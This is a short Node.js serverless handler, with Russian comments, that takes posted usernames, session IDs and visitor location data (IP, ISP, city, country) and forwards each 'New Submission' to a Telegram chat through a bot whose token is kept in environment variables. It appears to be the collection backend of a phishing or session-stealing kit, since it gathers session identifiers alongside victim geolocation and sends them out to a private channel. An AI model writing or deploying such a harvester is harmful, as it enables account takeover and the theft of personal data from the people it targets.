const fetch = require('node-fetch');  // Vercel имеет его по умолчанию

module.exports = async (req, res) => {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Only POST allowed' });
  }

  try {
    const { username, sessionId, lang, locationData = {} } = req.body;

    // Ключи из env vars (скрыты!)
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({ error: 'Server config missing' });
    }

    // Формируем сообщение (как в твоём коде)
    let message = `🎯 New Submission (${lang || 'en'})\n\n` +
                  `👤 Username: ${username || 'Unknown'}\n` +
                  `🔑 Session ID: ${sessionId || 'Unknown'}\n\n` +
                  `📍 Location Info:\n` +
                  `${locationData.flag || '🏳️'} Country: ${locationData.country || 'Unknown'}\n` +
                  `🏙️ City: ${locationData.city || 'Unknown'}, ${locationData.region || 'Unknown'}\n` +
                  `🌐 IP: ${locationData.ip || 'Unknown'}\n` +
                  `🔌 ISP: ${locationData.isp || 'Unknown'}`;

    // Если сообщение длинное — шлём как файл (как раньше)
    if (message.length > 4000) {
      const formData = new FormData();
      formData.append('chat_id', CHAT_ID);
      formData.append('document', new Blob([message], { type: 'text/plain' }), `submission_${Date.now()}.txt`);
      formData.append('caption', `${locationData.flag || '🏳️'} New Submission\n👤 ${username}\n🌐 ${locationData.ip || 'Unknown'} (${locationData.country || 'Unknown'})`);

      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
        method: 'POST',
        body: formData
      });
      if (!tgResponse.ok) throw new Error('TG sendDocument failed');
    } else {
      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
      });
      if (!tgResponse.ok) throw new Error('TG sendMessage failed');
    }

    return res.status(200).json({ success: true, message: 'Sent to TG!' });
  } catch (error) {
    console.error('Error:', error);
    return res.status(500).json({ success: false, error: error.message });
  }
};
